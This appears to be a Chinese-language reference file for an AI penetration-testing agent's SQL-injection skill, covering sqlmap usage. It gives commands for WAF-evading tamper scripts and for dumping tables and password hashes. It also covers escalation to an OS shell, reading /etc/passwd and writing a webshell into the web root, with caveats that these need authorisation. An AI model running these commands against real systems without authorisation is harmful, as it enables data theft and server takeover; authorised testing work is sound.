# sqlmap 工作流与选型

本文件是 [sql-injection SKILL.md](../SKILL.md) 的 sqlmap 自动化收口细节。SKILL.md 只放方法学决策树。

## 1. level / risk / technique 选型

### level（测试覆盖面，1-5）
| level | 测什么 | 何时用 |
|---|---|---|
| 1 | URL 参数（默认） | 已知参数注入点 |
| 2 | + HTTP Header 基础 | 探 Header |
| 3 | + User-Agent / Referer / Cookie | **Header/Cookie 注入必升到 3+** |
| 4 | + 更多冷门 Header | 类似上面 |
| 5 | 全部含 Host/任意字段 | 最后兜底 |

### risk（payload 危险度，1-3）
| risk | 加什么 | 何时用 |
|---|---|---|
| 1 | 默认 Or-based + 时间 | 默认 |
| 2 | + 基于报错的 Or | 想测报错类型 |
| 3 | + 堆叠 / Or / 注释 | 已知堆叠可用；会改数据库状态，慎用 |

### technique（限定注入类型，加速）
```
-T U  = UNION  联合查询
-T E  = Error  报错
-T B  = Boolean 盲注
-T T  = Time   时间盲注
-T Q  = Stacked query 内联
-TQUE= 可组合: -T EB  只跑报错+布尔
```
**手工探明类型后用 `-T` 限定**，避免 sqlmap 在已确认非联合的目标上浪费时间试 UNION。

---

## 2. 定点注入（星号法）

当注入点不在标准参数里（Header/JSON/路径/定制 body），用 `*` 标记注入点：

```bash
# Header
sqlmap -u "http://t/" --headers="X-Forwarded-For: *" --level=3

# Cookie
sqlmap -u "http://t/" --cookie="session=*" -p session --level=3

# JSON body（* 在值里）
sqlmap -u "http://t/api" --data='{"user":"*","id":1}' --headers="Content-Type: application/json"

# 路径
sqlmap -u "http://t/user/*"

# POST raw
sqlmap -u "http://t/" --data='a=1&b=*&c=3'
```

---

## 3. WAF tamper 选型

按 WAF 指纹选 tamper 组合（逗号串接，sqlmap 依次应用）：

| WAF / 场景 | tamper |
|---|---|
| 通用（空格过滤） | `space2comment` |
| 通用（大小写关键字过滤） | `between,charunicodeencode` |
| ModSecurity | `modsecurityversioned,modsecurityzerov2` |
| Cloudflare | `charunicodeencode,space2comment` |
| 关键字全过滤 (union/select) | `halfversionedmorekeywords,versionedmorekeywords` |
| MySQL magic_quotes/addslashes | `apostrophemask, chardoubleencode` |
| Apache/PHP addslashes | `percentage, charencode` |

查全部：`ls /usr/share/sqlmap/tamper/`（镜像已 apt 装 sqlmap）。

```bash
# 实测：先跑无 tamper 确认 WAF 拦
sqlmap -u "..." --batch
# 被拦 → 加 tamper 重跑
sqlmap -u "..." --tamper=space2comment,between --batch --level 3
```

---

## 4. 高级收口

### 取数据
```bash
sqlmap -u "..." --current-db                        # 当前库
sqlmap -u "..." --current-user                      # 当前用户
sqlmap -u "..." --is-dba                            # 是否 DBA（影响 INTO OUTFILE/UDF 可行性）
sqlmap -u "..." --dbs                               # 全库
sqlmap -u "..." -D <db> --tables                    # 库的表
sqlmap -u "..." -D <db> -T <tbl> --columns          # 表的列
sqlmap -u "..." -D <db> -T <tbl> --dump             # dump 表
sqlmap -u "..." -D <db> -T <tbl> --dump --start=1 --stop=100   # 限量
sqlmap -u "..." --sql-query="SELECT username,password FROM users"  # 任意查询
sqlmap -u "..." --passwords                         # 抓 DB 用户密码哈希
```

### RCE 升级（高危，授权才用）
```bash
sqlmap -u "..." --os-shell          # 尝试 INTO OUTFILE/UDF/xp_cmdshell 拿 shell
sqlmap -u "..." --os-cmd="id"       # 单条命令
sqlmap -u "..." --file-read="/etc/passwd"   # 读文件
sqlmap -u "..." --file-write="x.php" --file-dest="/var/www/html/x.php"  # 写 webshell
```

**`--os-shell` Пути**：
- MySQL：`union` 写 `INTO OUTFILE`（需 FILE 权限 + secure_file_priv 未锁 + web 可达路径）
- MySQL：UDF（需 DLL/so 落 plugin dir，需 DBA）
- MSSQL：`xp_cmdshell`（默认可能禁，sqlmap 自动 `sp_configure` 开）
- PG：`COPY TO/FROM PROGRAM`

### 二阶注入
```bash
# 注入点在 A 页（注册），响应在 B 页（profile）
sqlmap -u "http://t/register" --data="username=*&email=a@b" --second-order="http://t/profile"
```
sqlmap 在 A 注入，根据 B 的响应判定。`--second-url` 同义。

---

## 5. 输出解析要点

sqlmap stdout 关键行：
- `[INFO] testing ...` — 探测中
- `[INFO] GET/POST parameter 'id' is vulnerable` — **确认注入点**
- `[INFO] back-end DBMS: MySQL >= 5.5` — 确认 DBMS 版本
- `[INFO] available databases [N]: [...]` — 库清单
- `sqlmap identified the following injection point(s)` — 总结块

`--output-dir` + `--results-file` 落盘结构化结果，供 `document_finding` 取证。

---

## 6. 常见坑

- **`--batch` 永远加**：不加会交互卡死。
- **`--flush-session`**：缓存的 session 会让重测不触发，换 payload 列要 flush。
- **`--random-agent`**：换 UA 绕频控。
- **`--delay 1` / `--timeout 30`**：慢盲注别超时丢判定。
- **大表 dump 用 `--threads`**：默认 1 线程慢，`--threads=5` 提速（太高触发 WAF）。
- **不要在生产 SRC 上 `--os-shell` / `--dump`**：点到即止只取证明性的几行。
